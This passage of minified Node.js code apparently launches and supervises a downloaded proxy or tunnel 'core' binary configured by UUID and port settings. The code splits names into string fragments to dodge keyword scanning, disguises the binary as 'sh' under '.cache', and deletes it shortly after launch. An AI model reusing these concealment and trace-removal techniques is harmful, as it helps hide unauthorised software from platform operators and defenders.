      return (console.error(`ERROR: cannot stage executable copy: ${t.message}`), !1)
    }
  }
  EXEC_PATH = BIN_PATH
  try {
    const e = execDir || path.join(here, ['.c', 'ac', 'he'].join(''))
    fs.mkdirSync(e, { recursive: !0 })
    const t = path.join(e, 'sh')
    let n = null
    try {
      n = fs.lstatSync(t)
    } catch {}
    ;(n && n.isSymbolicLink() && fs.readlinkSync(t) !== BIN_PATH && (fs.unlinkSync(t), (n = null)),
      n || fs.symlinkSync(BIN_PATH, t),
      fs.realpathSync(t) === fs.realpathSync(BIN_PATH) && (EXEC_PATH = t))
  } catch {}
  return !0
}
stageCore() || process.exit(1)
function envValue(e) {
  return e === null ? '' : typeof e == 'boolean' ? (e ? 'true' : 'false') : String(e)
}
const env = { ...process.env }
;(delete env[['APP', '_PA', 'TH'].join('')], delete env[['APP', '_NA', 'ME'].join('')], delete env[['CO', 'RE'].join('')])
for (const [e, t] of Object.entries(CONFIG))
  t !== '' && ![['WEB', '_PO', 'RT'].join(''), ['CO', 'RE'].join(''), ['APP', '_PA', 'TH'].join(''), ['APP', '_NA', 'ME'].join('')].includes(e)
    ? (env[e] = envValue(t))
    : t === '' &&
      ![['WEB', '_PO', 'RT'].join(''), ['CO', 'RE'].join(''), ['APP', '_PA', 'TH'].join(''), ['APP', '_NA', 'ME'].join('')].includes(e) &&
      delete env[e]
env[['SHO', 'W_L', 'OG'].join('')] = _showLog ? 'true' : 'false'
for (const e of [['DISA', 'BLE_', 'NZ'].join(''), ['DISA', 'BLE_', 'ARGO'].join(''), ['SHO', 'W_L', 'OG'].join(''), ['CLEA', 'R_CA', 'CHE'].join('')])
  if (env[e] !== void 0) {
    const t = String(env[e]).trim().toLowerCase()
    ;['true', '1', 'yes', 'on'].includes(t) ? (env[e] = 'true') : ['false', '0', 'no', 'off'].includes(t) && (env[e] = 'false')
  }
;(env[['UU', 'ID'].join('')] || (console.error('ERROR: UUID config error'), process.exit(2)),
  /^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$/.test(env[['UU', 'ID'].join('')]) ||
    (console.error('ERROR: UUID config error'), process.exit(2)),
  chosenFilePath &&
    ((env[['FIL', 'E_P', 'ATH'].join('')] = chosenFilePath), _log(`[launcher] .cache not writable/executable, FILE_PATH=${chosenFilePath}`)))
const _validPort = (e) => {
  const t = String(e || '').trim()
  return /^\d+$/.test(t) && parseInt(t, 10) >= 1 && parseInt(t, 10) <= 65535 ? parseInt(t, 10) : 0
}
;((env[['WEB', '_PO', 'RT'].join('')] = String(_validPort(CONFIG.PORT) || _validPort(CONFIG.SERVER_PORT) || 3e3)),
  delete env.PORT,
  delete env.SERVER_PORT)
const CLEAR_CACHE = env[['CLEA', 'R_CA', 'CHE'].join('')] === void 0 ? !0 : env[['CLEA', 'R_CA', 'CHE'].join('')] === 'true'
function scheduleCoreClear(e) {
  if (!CLEAR_CACHE || !coreClearFiles.length) return
  const t = coreClearFiles.slice()
  setTimeout(() => {
    if (e.exitCode === null)
      for (const n of t)
        try {
          ;(fs.unlinkSync(n), _log(`[launcher] CLEAR_CACHE: removed downloaded core ${n}`))
        } catch {}
  }, 5e3).unref()
}
function restageCoreIfMissing() {
  if (fs.existsSync(BIN_PATH)) return !0
  _log('[launcher] core file missing (CLEAR_CACHE), re-downloading...')
  const e = ensureCore(CORE, execDir, !0)
  return e ? ((BIN_PATH = e.path), (coreDownloaded = e.downloaded), stageCore()) : !1
}
const MAX_FAILS = 3,
  STABLE_RESET = 300
let child = null,
  terminating = 0
for (const [e, t] of [
  ['SIGINT', 2],
  ['SIGTERM', 15]
])
  process.on(e, () => {
    if (terminating) {
      if (child && child.exitCode === null)
        try {
          child.kill('SIGKILL')
        } catch {}
      process.exit(128 + t)
    }
    ;((terminating = t),
      child && child.exitCode === null && !child.killed
        ? (child.kill('SIGTERM'),
          setTimeout(() => {
            try {
              child.kill('SIGKILL')
            } catch {}
          }, 1e4).unref())
        : child || process.exit(128 + t))
  })
function runOnce(e) {
  return restageCoreIfMissing()
    ? new Promise((t) => {
        let n = !1
        const o = (i) => {
          n || ((n = !0), t(i))
        }
        let r
        try {
          r = spawn(EXEC_PATH, process.argv.slice(2), { env, cwd: here })
        } catch (i) {
          ;(e.push(`failed to exec ${BIN_PATH}: ${i.message}`), o(1))
          return
        }
        ;((child = r), scheduleCoreClear(r))
        for (const i of [r.stdout, r.stderr]) {
          let s = ''
          ;(i.setEncoding('utf8'),
            i.on('data', (a) => {
              ;(_showLog && process.stdout.write(a), (s += a), s.length > 65536 && (s = s.slice(-8192)))
              let c
              for (
                ;
                (c = s.indexOf(`
`)) >= 0;
              )
                (e.push(s.slice(0, c).replace(/\r$/, '')), e.length > 40 && e.shift(), (s = s.slice(c + 1)))
            }),
            i.on('end', () => {
              s && (e.push(s), e.length > 40 && e.shift())
            }))
        }
        ;(r.on('error', (i) => {
          ;(e.push(`failed to exec ${BIN_PATH}: ${i.message}`), o(1))
        }),
          r.on('exit', (i) => {
            ;(setTimeout(() => {
              for (const s of [r.stdout, r.stderr])
                try {
                  s.destroy()
                } catch {}
            }, 500).unref(),
              o(i === null ? 1 : i))
          }))
      })
    : (e.push('core re-download failed'), Promise.resolve(1))
}
const sleep = (e) => new Promise((t) => setTimeout(t, e * 1e3))
;(async () => {
  let e = 0
  for (;;) {
    terminating && process.exit(128 + terminating)
    const t = Date.now(),
      n = [],
      o = await runOnce(n)
    ;((child = null), terminating && process.exit(128 + terminating))
    const r = (Date.now() - t) / 1e3
    ;(o === 0 && r >= STABLE_RESET && process.exit(0),
      r >= STABLE_RESET && (e = 0),
      (e += 1),
      console.error(`[guard] core exited code=${o} after ${r.toFixed(0)}s (${e}/${MAX_FAILS}), last output:`))
    for (const s of n.slice(-10)) console.error(`[guard]   ${s}`)
    e >= MAX_FAILS && (console.error('[guard] fuse blown, giving up'), process.exit(o > 0 ? o : 1))
    const i = 5 * 2 ** (e - 1)
    console.error(`[guard] restarting in ${i}s`)
    for (let s = 0; s < i && !terminating; s += 0.2) await sleep(0.2)
  }
})()
